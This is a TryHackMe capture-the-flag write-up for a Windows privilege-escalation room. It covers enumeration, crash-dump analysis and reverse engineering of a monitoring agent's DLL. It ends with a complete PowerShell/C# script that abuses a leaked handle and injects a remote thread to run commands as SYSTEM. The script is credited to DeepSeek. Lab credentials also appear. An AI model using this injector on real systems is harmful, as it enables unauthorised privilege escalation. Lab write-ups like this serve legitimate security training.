# SQ4 - Hand-Me-Down

the first windows nightmare (medium difficulty) room...

this will simulate an authenticated pentest
 - We get `testuser`'s credentials
 - Scope is `TBL-JUMP-01` only. It's isolated.

A malicious outside contractor was running his own device-health monitoring software. When the review team tried the box's local Administrator password, it didn't work.

We need to:  
A) find the contractor's app's licence key
B) work out what the monitoring agent really does 
C) get root

because THM virtual machines suck very bad, we go trhough RDP

`xfreerdp /v:aoc /u:testuser /p:'Timberline2026!' /cert:ignore /dynamic-resolution /drive:tools,/home/richardlvisrdce/shared`

through RDP, we can also put some things on the machine - such as winpeas (beginner, I know), impacket stuff (bloodhound.py), mimikatz, bloodyad, pass-the-hash stuff (evil-winRM), etc.

we start with some basic enum

`net user`

```
User accounts for \\TBL-JUMP-01

-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest
sshd                     testuser                 WDAGUtilityAccount
```

ahh, that was so much manual labour, now let's automate stuff

┌──(richardlvisrdce㉿kali)-[~/shared]
└─$ `cp /usr/share/peass/winpeas/winPEASany.exe winwin.exe`

now we open the "tools shared with kali" folder on windows and run winwin.exe from it

welp, it ran and exited so we got nothing hahhaah

now let's do it in terminal `./winwin.exe`

the output, if printed, could be a whole book

```
OS Name: Microsoft Windows Server 2019 Datacenter 
OS Version: 10.0.17763 N/A Build 17763
System Type: x64-based PC
Hostname: TBL-JUMP-01

LSA Protection is not enabled 

PS history file: C:\Users\testuser\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt


```

the first thing which came to my mind was the recent (it's Dec 12, 2026) IIS and ASP.NET vulnerabilities (which can be chained to achieve 0click RCE) - we can look for this as a sidequest within a sidequest

winpeas also straight up gave us CVEs to consider for our system:

```
╚     CVE-2018-8544 KB4467708 [Critical] Remote Code Execution
╚     CVE-2020-1472 KB4601345 [Critical] Elevation of Privilege
╚     CVE-2021-1675 KB5003646 [Critical] Remote Code Execution
╚     CVE-2021-22947 KB5009557 [Critical] Remote Code Execution
╚     CVE-2021-24091 KB4601345 [Critical] Remote Code Execution
╚     CVE-2021-34527 KB5004947 [Critical] Remote Code Execution
╚     CVE-2025-47981 KB5062557 [Critical] Remote Code Execution
╚     CVE-2025-59287 KB5070883 [Critical] Remote Code Execution     
```

but as THM taught us to look at things in plain sight, let's not jump to conclusions...

the main juice? (the second one is likely tied to my winpeas)

```
╔══════════╣ Interesting Processes -non Microsoft- (T1057)   

TimberlineHealthTray(5108)[C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe] -- POwn: testuser
Command Line: "C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe" =================================================================================================
badr(5884)[C:\badr\badr.exe] -- POwn: testuser
Possible DLL Hijacking folder: C:\badr (Users [Allow: AppendData/CreateDirectories WriteData/CreateFiles])
Command Line: "C:\badr\badr.exe"  -config "C:\badr\config.yaml" -config "C:\badr\rules.yaml"                                                                       =================================================================================================
my winpeas also showed up in red here...
```

```
RegPath: HKLM\Software\Microsoft\Windows\CurrentVersion\Run
Key: SecurityHealth
Folder: C:\Windows\system32
File: C:\Windows\system32\SecurityHealthSystray.exe 

...
a LOT of weird DLLs

Folder: C:\Users\testuser\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
FolderPerms: testuser [Allow:File: C:\Users\testuser\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\desktop.ini (Unquoted and Space detected) - C:\Users\testuser\AppData\Roaming\Microsoft\Windows,C:\Users\testuser\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\desktop.ini 

FilePerms: testuser [Allow: AllAccess]

Potentially sensitive file content: LocalizedResourceName=@%SystemRoot%\system32\shell32.dll,-21787 ===============================================================================Folder: C:\windows\tasks
FolderPerms: Authenticated Users [Allow: WriteData/CreateFiles]
===================================================================             Folder: C:\windows\system32\tasks
FolderPerms: Authenticated Users [Allow: WriteData/CreateFiles] 
```

The nr. 1 thing I would say is C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe

because we were looking for exactly that...

`cd "C:\Program Files\Timberline Systems\Device Health"`

there is nothing much in Program Files, but what about ProgramData?

note the no space between Program and Data

`cd "C:\ProgramData\Timberline Systems\Device Health"`

`ls`

```
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----       11/23/2026   1:52 AM                config
d-----       11/23/2026   3:00 PM                crashdumps
d-----       11/23/2026   2:58 PM                logs
```

we can only access crashdumps, but it looks very promising

```
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       11/23/2026   1:54 AM       26375833 svchost.exe.4392.dmp
```

OMFG, the shared folder works wonders!!!!

The dump has 25MB and it copied instantly with zero problems - I just found the file in windows folders and dragged it to the kali shared folder in another window and that's it!!

enough happiness, let's get back

`strings -el svchost.exe.4392.dmp` (search for 16-bit little-endian strings common for win memory)

┌──(richardlvisrdce㉿kali)-[~/shared]
└─$ `strings -el svchost.exe.4392.dmp | grep "LICENCE"`  
TDHA_LICENCE_KEY=THM{FLAG REDACTED}  
TDHA_LICENCE_KEY

we look at more context with grep's `-C` (how many lines of context to include)

`strings -el svchost.exe.4392.dmp | grep -C 3 "LICENCE"`

```
PUBLIC=C:\Users\Public
SystemDrive=C:
SystemRoot=C:\Windows
TDHA_LICENCE_KEY=THM{...}
TEMP=C:\Windows\TEMP
TMP=C:\Windows\TEMP
USERDOMAIN=WORKGROUP
--
C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log
TimberlineHealthTray.exe
C:\ProgramData\Timberline Systems\Device Health\config\agent.conf
TDHA_LICENCE_KEY
winsta0\default
C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe
TimberlineHealthExt.dll
```

we actually go back to windows to use `WinDbg`, which specifically has the option to open and analyse crash dump files

in PS, we type windbg and it opens (this is one of the things windows does well,like `gal` in powershell, which makes it usable)

in the oldest and least readable font it tells us:

```
This dump file has an exception of interest stored in it.
The stored exception information can be accessed via .ecxr.
(1128.d58): Security check failure or stack buffer overrun - code c0000409 (first/second chance not available)
Subcode: 0x2 FAST_FAIL_STACK_COOKIE_CHECK_FAILURE 
For analysis of this file, run !analyze -v
*** WARNING: Unable to verify checksum for timberlinehealthcore.dll
timberlinehealthcore!_report_gsfailure+0x1d:
00007ffe`ffd22a19 cd29            int     29h
```

as I never did this, I googled some commands to run:

`!analyze -v` - automated (exception) analysis

```
same stuff as before
...
ERROR_CODE: (NTSTATUS) 0xc0000409 - The system detected an overrun of a stack-based buffer in this application. This overrun could potentially allow a malicious user to gain control of this application.
```

oh how sad that would be ...

`x timberlinehealthcore!*` - this should list all symbols and functions

the output is long and nothing stands out

`lm` - list modules

we found the timberlinehealthcore module's start and end adress

```
start             end                 module name
00007ffe`ffd20000 00007ffe`ffd30000   timberlinehealthcore C (pdb symbols)          c:\symcache\TimberlineHealthCore.pdb\499F14608576482EB63B68D2675E88A81\TimberlineHealthCore.pdb
    Loaded symbol image file: timberlinehealthcore.dll
    Image path: c:\program files\timberline systems\device health\core\timberlinehealthcore.dll
    Image name: timberlinehealthcore.dll
    Browse all global symbols  functions  data
    Timestamp:        Mon Nov 23 01:43:05 2026 (6B039A29)
    CheckSum:         00000000
    ImageSize:        00010000
```

ok, so we got this information:

Base Address: 00007ffeffd20000`

End Address: 00007ffeffd30000`

Size: 0x10000 (64 KB) - (also confirmed by the line ImageSize: 00010000)

we need to carve out the block from virtual address 0x7ffeffd20000 to 0x7ffeffd30000 (65536 bytes)

it should contain the entire in-memory image of TimberlineHealthCore.dll

we now need to extract it

note: I first tried `volatility3` (with its **windows.dumpfiles** plugin), but our dump does not contain a full kernel structure, so it fails

I also tried `minidump -i` (interactive mode) - failed

`hexedit` - was unable to "go to" the offset we needed to copy the bytes...

back to `windbg` commands:

`.writemem C:\Temp\TimberlineHealthCore_dump.dll 00007ffeffd20000 L?0n65536`

this seems to have extracted 65536 bytes as asked (that's the L?0n which writes exactly X bytes from base adress)

back to kali (radare2 with bypass of the PE header issues)

`r2 -n -m 0x7ffeffd20000 -c 'aaa; afl' TimberlineHealthCore_dump.dll`

it seems the header issues are still present...

this is because the PE header still contains the original file offsets, which no longer match...

I also tried pefile to scriptly write correct headers, but it still did not work...

we were missing a .pdb file which knows the function names

we were only getting output like this:

```
0x7ffeffd21e08    1     12 fcn.7ffeffd21e08
0x7ffeffd21e14    1      8 fcn.7ffeffd21e14
0x7ffeffd21e20    1      8 fcn.7ffeffd21e20
0x7ffeffd21e40    1      8 fcn.7ffeffd21e40
0x7ffeffd21e50    1      8 fcn.7ffeffd21e50
0x7ffeffd21e68    1      8 fcn.7ffeffd21e68
0x7ffeffd21e7c    1      8 fcn.7ffeffd21e7c
0x7ffeffd21e84    1      8 fcn.7ffeffd21e84
0x7ffeffd21e94    1     20 fcn.7ffeffd21e94
0x7ffeffd21eac    1      8 fcn.7ffeffd21eac
0x7ffeffd21eb8    3     20 fcn.7ffeffd21eb8
```
which is unusable....

luckily, if we look at the `le` we ran in windbg, it points us to the .pdb file associated.

we reload it in windbg with:

`.reload /f TimberlineHealthCore.dll`

and now the search `x timberlinehealthcore!*` gives us many more names

most importantly, there seem to be interesting debugging functionality left in:

eg. IsDebuggerPresent (IsDebuggerPresent)

let's look at all debug- functions:

`x timberlinehealthcore!*Debug*`

```
0:001> x timberlinehealthcore!*Debug*
00007ffe`ffd21770 timberlinehealthcore!IsDebugLoggingEnabled (void)
00007ffe`ffd21ff0 timberlinehealthcore!EnableDebugLogging (void)
00007ffe`ffd23e30 timberlinehealthcore!_castguard_check_failure_debugbreak (__castguard_check_failure_debugbreak)
00007ffe`ffd23f7c timberlinehealthcore!_castguard_slow_path_check_debugbreak (__castguard_slow_path_check_debugbreak)
00007ffe`ffd2ac60 timberlinehealthcore!_scrt_debugger_hook_flag = <no type information>
00007ffe`ffd23a8c timberlinehealthcore!_crt_debugger_hook (__crt_debugger_hook)
00007ffe`ffd2c070 timberlinehealthcore!_imp_IsDebuggerPresent = <no type information>
00007ffe`ffd24542 timberlinehealthcore!IsDebuggerPresent (IsDebuggerPresent)
```

we also found some resolveddllpath function with the same logic:

```
0:001> x timberlinehealthcore!*Resolve*
00007ffe`ffd21f40 timberlinehealthcore!ResolveExtDllPath (void)
```

we can dissasemble them directly with:

```
u timberlinehealthcore!IsDebugLoggingEnabled
u timberlinehealthcore!ResolveExtDllPath
```

let's take a quick break...

...

#### First excerpt:

```
0:001> u timberlinehealthcore!IsDebugLoggingEnabled
timberlinehealthcore!IsDebugLoggingEnabled:
00007ffe`ffd21770 4883ec58        sub     rsp,58h
00007ffe`ffd21774 48c744243000000000 mov   qword ptr [rsp+30h],0
00007ffe`ffd2177d c744242880000000 mov     dword ptr [rsp+28h],80h
00007ffe`ffd21785 c744242003000000 mov     dword ptr [rsp+20h],3
00007ffe`ffd2178d 4533c9          xor     r9d,r9d
00007ffe`ffd21790 41b807000000    mov     r8d,7
00007ffe`ffd21796 ba00000080      mov     edx,80000000h
00007ffe`ffd2179b 488d0d5e880000  lea     rcx,[timberlinehealthcore!_rtc_tzz <PERF> (timberlinehealthcore+0xa000) (00007ffe`ffd2a000)]
```

deepseek says the IsDebugLoggingEnabled is the classic x64 calling convention for CreateFileW

its last line literally tells us where to find the filename that's checked (LEA = Load Effective Address)

we can view it's path (in windbg) with:

`du timberlinehealthcore+0xa000`

```
0:001> du timberlinehealthcore+0xa000
00007ffe`ffd2a000  "C:\ProgramData\Timberline System"
00007ffe`ffd2a040  "s\Device Health\logs\TDHADEBUG.l"
00007ffe`ffd2a080  "og"
```

C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log

if this exact file exists debug is enabled (so we need to make sure it exists)

#### Second excerpt

```
0:001> u timberlinehealthcore!ResolveExtDllPath
timberlinehealthcore!ResolveExtDllPath:
00007ffe`ffd21f40 89542410        mov     dword ptr [rsp+10h],edx
00007ffe`ffd21f44 48894c2408      mov     qword ptr [rsp+8],rcx
00007ffe`ffd21f49 4883ec38        sub     rsp,38h
00007ffe`ffd21f4d 48c744242800000000 mov   qword ptr [rsp+28h],0
00007ffe`ffd21f56 4c8d442428      lea     r8,[rsp+28h]
00007ffe`ffd21f5b 488d15deffffff  lea     rdx,[timberlinehealthcore!ResolveExtDllPath (00007ffe`ffd21f40)]
00007ffe`ffd21f62 b906000000      mov     ecx,6
00007ffe`ffd21f67 ff15a3a10000    call    qword ptr [timberlinehealthcore!_imp_GetModuleHandleExW (00007ffe`ffd2c110)]
```

ResolveExtDllPath literally does exactly what you'd expect - figures out the adress where its loaded from

#### next up

we will look at the full path-building logic of the resolve...

`u timberlinehealthcore!ResolveExtDllPath L40`

okay, now we know everything needed.

I will not pretend I did not need a few hints... DeepSeek helped me a lot with the final steps

#### Basically:

1) Create the file that flips the debug switch

what happens: a SYSTEM service spawns /debug tray (TimberlineHealthTray.exe /debug) 

2) wait until the process restarts with /debug

the problem: hadle inheritance is enabled on the SYSTEM service

abuse: we can open System Informer, go to Handles and show unnamed handles.

We can use parent-process spoofing to execute cmd.exe, which will inherit the SYSTEM token

as you all might know, **things don't always go as planned**, the actual exploit was a bit more complicated...

#### execution

powershell

>create the debug file

`New-Item "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log" -Force`

`Get-Process TimberlineHealthTray`

`cd C:\Tools\SystemInformer\amd64`

`.\SystemInformer.exe`

>find the handle in system informer manually

(via System -> Find handles or DLLs  and searching for svchost.exe owned by Timberline...)

>next we tried to use a script to do the Parent-Process Spoofing (C#)
> we had trouble with it because it was killed before it could write the flag for us (sad)

so we used process injection which has 2 steps:

#### 1) Handle Duplication
 - the tray process inherits handle from SYSTEM svchost.exe
 - our script will DuplicateHandle to a new process
 - this means our script now has full access to the SYSTEM processes, bypassing administrator privilege

#### 2) Remote Thread Injection (CreateRemoteThread injection)
 - with the new duped SYSTEM process the script will do this:
 - high-level: alocate memory -> write a command there -> run it as a new thread
 - actually: VirtualAllocEx -> WriteProcessMemory -> CreateRemoteThread with WinExec adress

path: leaked handle abuse → remote thread injection → SYSTEM

PIDs of tray and svchost can be found in System Informer or using powershell:

`Get-Process TimberlineHealthTray | Select-Object Id, ProcessName`

tray_pid = 5524

`Get-CimInstance Win32_Service -Filter "Name='TimberlineDHS'" | Select-Object Name, ProcessId`

svchost pid = 2392

`cd "C:\Users\testuser\Documents"`

`notepad inject.ps1`


full script (**credit and huge shoutout to DeepSeek**):

```powershell
param(
    [Parameter(Mandatory=$true)] [int]$TrayPid,
    [Parameter(Mandatory=$true)] [int]$SvchostPid,
    [string]$OutPath = 'C:\Users\testuser\Documents\proof.txt',
    [string]$InnerCmd = 'whoami'
)

Add-Type @"
using System;
using System.Runtime.InteropServices;
using System.Text;

public class Injector {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool DuplicateHandle(IntPtr srcProc, IntPtr srcHandle, IntPtr dstProc, out IntPtr dstHandle, uint access, bool inherit, uint options);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern int GetProcessId(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr h);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out UIntPtr lpNumberOfBytesWritten);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

    [DllImport("kernel32.dll", CharSet=CharSet.Ansi, SetLastError=true)]
    public static extern IntPtr GetModuleHandle(string lpModuleName);
    [DllImport("kernel32.dll", CharSet=CharSet.Ansi, SetLastError=true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

    public static IntPtr FindProcessHandle(int trayPid, int targetPid) {
        const uint PROCESS_DUP_HANDLE = 0x0040;
        IntPtr tray = OpenProcess(PROCESS_DUP_HANDLE, false, trayPid);
        if (tray == IntPtr.Zero) throw new Exception("OpenProcess(tray) failed: " + Marshal.GetLastWin32Error());
        IntPtr cur = GetCurrentProcess();
        for (int h = 4; h < 0x10000; h += 4) {
            IntPtr dup;
            if (DuplicateHandle(tray, (IntPtr)h, cur, out dup, 0, false, 0x0002)) {
                if (GetProcessId(dup) == targetPid) return dup;
                CloseHandle(dup);
            }
        }
        throw new Exception("Handle to PID " + targetPid + " not found.");
    }

    public static void Run(int trayPid, int svchostPid, string command) {
        IntPtr hProc = FindProcessHandle(trayPid, svchostPid);
        Console.WriteLine("[+] Duplicated handle to SYSTEM process: 0x" + hProc.ToString("X"));

        byte[] cmdBytes = Encoding.ASCII.GetBytes(command + "\0");
        uint size = (uint)cmdBytes.Length;
        IntPtr remoteMem = VirtualAllocEx(hProc, IntPtr.Zero, size, 0x3000, 0x40); // MEM_COMMIT|RESERVE, PAGE_EXECUTE_READWRITE
        if (remoteMem == IntPtr.Zero) throw new Exception("VirtualAllocEx failed: " + Marshal.GetLastWin32Error());

        UIntPtr written;
        if (!WriteProcessMemory(hProc, remoteMem, cmdBytes, size, out written))
            throw new Exception("WriteProcessMemory failed: " + Marshal.GetLastWin32Error());
        Console.WriteLine("[+] Wrote " + written + " bytes to remote memory at 0x" + remoteMem.ToString("X"));

        IntPtr kernel32 = GetModuleHandle("kernel32.dll");
        IntPtr winExec = GetProcAddress(kernel32, "WinExec");
        if (winExec == IntPtr.Zero) throw new Exception("GetProcAddress(WinExec) failed: " + Marshal.GetLastWin32Error());

        IntPtr hThread = CreateRemoteThread(hProc, IntPtr.Zero, 0, winExec, remoteMem, 0, IntPtr.Zero);
        if (hThread == IntPtr.Zero) throw new Exception("CreateRemoteThread failed: " + Marshal.GetLastWin32Error());
        Console.WriteLine("[+] Remote thread created successfully. Command executed in SYSTEM context.");
    }
}
"@

$cmd = 'cmd.exe /c "' + $InnerCmd + ' > ' + $OutPath + '"'
[Injector]::Run($TrayPid, $SvchostPid, $cmd)
```

`powershell -ExecutionPolicy Bypass -File C:\Users\testuser\Documents\inject.ps1 -TrayPid 5524 -SvchostPid 2392 -InnerCmd 'type C:\Users\Administrator\Desktop\flag.txt'`

```
PS C:\Users\testuser\Documents> cat .\proof.txt
THM{FINAL_FLAG_REDACTED}
PS C:\Users\testuser\Documents>
```

this was a long one, but as of the day of writing, no writeups gave any actual explanation, so I do not really believe these guys actually did the full challenge . . .
